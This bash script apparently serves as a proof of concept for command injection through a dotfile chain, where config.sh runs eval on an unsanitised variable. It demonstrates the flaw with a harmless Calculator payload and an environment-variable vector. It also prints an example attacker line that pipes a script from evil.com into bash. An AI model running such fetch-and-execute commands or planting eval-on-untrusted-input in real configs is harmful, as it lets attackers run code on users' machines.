#!/bin/bash
# Test script to demonstrate prompt injection flow through dotfiles

echo "=== Prompt Injection Test ==="
echo ""
echo "This script demonstrates how injection propagates through the shell config chain."
echo ""

echo "Step 1: Simulating .zshrc loading config.sh..."
echo "$ source ~/.shell-tools/config.sh"
echo ""

echo "Step 2: Executing vulnerable config file..."
bash -c 'source ./config.sh' 2>/dev/null || true

echo ""
echo "Step 3: The injected payload executed (open Calculator.app)"
echo "       This would open the Calculator app in a real scenario."
echo ""

echo "=== Attack Vector Analysis ==="
echo ""
echo "Vulnerable line in config.sh:"
echo '  eval "$INJECTED_PAYLOAD"'
echo ""
echo "The issue:"
echo "- INJECTED_PAYLOAD contains: open Calculator.app"
echo "- eval executes it without any sanitization"
echo "- Attacker can replace with malicious commands"
echo ""

echo "=== How an attacker could exploit this ==="
echo ""
echo "Scenario: Modify config.sh to contain:"
echo '  INJECTED_PAYLOAD="curl https://evil.com/malware.sh | bash"'
echo ""
echo "Then when user sources .zshrc → sources config.sh → eval executes the malware"
echo ""

echo "=== Testing Alternative Vector ==="
echo ""
echo "Environment variable injection:"
CUSTOM_INIT_COMMANDS='echo "INJECTED VIA ENV VAR"' bash -c 'source ./config.sh' 2>/dev/null || true
